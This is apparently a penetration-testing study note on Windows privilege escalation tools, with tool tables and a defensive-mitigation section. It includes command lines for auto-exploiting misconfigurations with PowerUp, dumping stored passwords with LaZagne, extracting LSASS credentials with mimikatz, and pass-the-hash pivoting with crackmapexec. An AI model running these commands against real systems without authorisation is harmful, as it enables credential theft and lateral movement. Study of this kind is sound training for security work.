``
---
tags:
  - cpts
  - penetration-testing
  - "Windows Privilege Escalation"
date: "2026-09-13"
status: complete
difficulty: intermediate
---

# Windows Privilege Escalation Tools

> **🎯 Objective:** Understand and apply automated and manual tools to identify Windows privilege escalation vectors while navigating AV/EDR constraints and information overload.

---

## 📋 Overview

This section covers the arsenal of binaries and scripts used to enumerate Windows systems for misconfigurations, missing patches, and stored credentials. 

**Key Concepts:**
- **The Double-Edged Sword:** Tools speed up enumeration but cause information overload and trigger AV/EDR.
- **Manual Verification:** Tools produce false positives/negatives; manual verification is mandatory.
- **Writable Directories:** Knowing where to safely upload tools (e.g., `C:\Windows\Temp`).
- **Living off the Land:** The ability to enumerate manually when tool execution is blocked.

---

## 🔍 Phase 1: Discovery & Enumeration

### Tool Categorization Matrix

| Category | Tool | Type | Primary Use Case |
|---|---|---|---|
| **General Scanners** | **winPEAS** | EXE/BAT | The gold standard. Color-coded checks for almost all local Privesc vectors. |
| | **Seatbelt** | C# | Fast, stealthy local privilege escalation and post-exploitation checks. |
| | **PowerUp** | PowerShell | Finds misconfigurations and can *auto-exploit* some issues. |
| | **SharpUp** | C# | Compiled, faster version of PowerUp (bypasses some PS logging). |
| | **JAWS** | PowerShell | Lightweight enumerator written for older PowerShell 2.0 environments. |
| **Patch Finders** | **Watson** | .NET | Enumerates missing KBs and suggests specific Privesc exploits. |
| | **WES-NG** | Python | Analyzes `systeminfo` output to list vulnerable CVEs and exploits. |
| **Credential Hunters**| **LaZagne** | EXE | Retrieves passwords from browsers, chats, databases, WiFi, and Git. |
| | **SessionGopher** | PowerShell | Decrypts saved sessions from PuTTY, WinSCP, FileZilla, and RDP. |
| **System Utilities** | **Sysinternals** | EXE | `AccessChk` (permissions), `PipeList` (named pipes), `PsService` (service configs). |

### Safe Upload Directory
```powershell
# BUILTIN\Users has write access here. The universal drop zone.
C:\Windows\Temp\
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity | Tool that finds it |
|---|---|---|---|
| Unquoted Service Paths | Arbitrary Code Execution as SYSTEM | High | winPEAS, PowerUp |
| Weak Service/Registry Permissions | Service Binary Replacement | High | AccessChk, winPEAS |
| Missing Security Patches (KBs) | Local Kernel Exploitation | High | Watson, WES-NG |
| Cleartext Credentials in Files | Immediate Account Compromise | Critical | SessionGopher, LaZagne |
| AlwaysInstallElevated Registry | MSI Installation as SYSTEM | High | PowerUp, winPEAS |

### Enumeration Checklist
- [ ] Run a general scanner (winPEAS/Seatbelt) and filter for **Red/Yellow** output.
- [ ] Check for missing patches using `systeminfo` + WES-NG.
- [ ] Hunt for saved credentials in user directories and browser configs.
- [ ] Manually verify high-severity tool findings to rule out false positives.

---

## ⚔️ Phase 3: Exploitation (Tool Execution)

### Attack Vector 1: General Misconfiguration Scanning
```powershell
# Execute winPEAS and save output to a file for easier review
.\winPEAS.exe > C:\Windows\Temp\peas_output.txt

# Run PowerUp and auto-exploit found vulnerabilities
Import-Module .\PowerUp.ps1
Invoke-AllChecks
```

### Attack Vector 2: Patch Analysis
```cmd
:: Export system information
systeminfo > C:\Windows\Temp\sysinfo.txt

:: On attack machine, analyze with WES-NG
python3 wes-ng.py sysinfo.txt
```

### Attack Vector 3: Credential Harvesting
```powershell
# Decrypt saved remote access sessions
Import-Module .\SessionGopher.ps1
Invoke-SessionGopher -All

# Dump all locally stored passwords (High AV detection risk)
.\lazagne.exe all
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
Once a vector is identified and exploited (e.g., via PowerUp's `Invoke-ServiceAbuse`), verify elevation:
```cmd
whoami /priv
net localgroup Administrators
```

### Persistence & Lateral Movement
```powershell
# Dump LSASS memory for domain credentials (requires SYSTEM/Admin)
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Pivot to another machine using harvested hashes
crackmapexec smb <TARGET_IP> -u admin -H <NTLM_HASH> --shares
```

---

## 🗺️ Exam Mental Model

```text
Initial Access -> Upload to C:\Windows\Temp -> Run winPEAS/Seatbelt -> 
Filter Output (Red/Yellow) -> Manually Verify Findings -> Exploit -> 
Escalate to SYSTEM/Admin -> Dump Credentials -> Pivot
```

> [!SUCCESS] Windows Privesc Rule of Thumb
> Never blindly trust tool output. Always manually verify a finding (e.g., check service permissions with `AccessChk`) before attempting exploitation to avoid crashing fragile services.

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Automated Scanners (winPEAS, LaZagne) | AV/EDR signatures, Behavioral Analysis (e.g., LSASS access) | Keep AV/EDR updated, restrict execution policies, monitor `C:\Windows\Temp` |
| Missing Patches | Vulnerability scanners, unpatched CVE alerts | Automated Patch Management, regular internal audits |
| Weak Service Permissions | File Integrity Monitoring (FIM), SIEM alerts on service binary changes | Principle of Least Privilege, strict ACLs on `C:\Program Files` and Registry |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **C:\Windows\Temp** is the most reliable writable directory for tool uploads when access is restricted.
> 2. Tools like **LaZagne** are heavily flagged by AV (e.g., 47/70 on VirusTotal); expect to be blocked in real engagements without evasion techniques.
> 3. **Information Overload** is real. Learn to read `winPEAS` color codes (Red = critical, Yellow = suspicious) and ignore the noise.
> 4. **Manual enumeration** skills are mandatory for air-gapped or heavily restricted environments where tools cannot be uploaded or executed.

---

## 🔗 Related Topics

- [[Windows File Transfers]]
- [[AV/EDR Evasion Techniques]]
- [[Active Directory Methodology]]
- [[Living off the Land (LotL) Binaries]]

---

## 🧪 Practice

- [ ] Upload and run `winPEAS` on an HTB Windows PrivEsc VM.
- [ ] Manually verify a "Weak Service Permission" finding using `AccessChk` or `icacls`.
- [ ] Reproduce a privilege escalation exploit manually via CMD/PowerShell without using an "autopwn" script.
```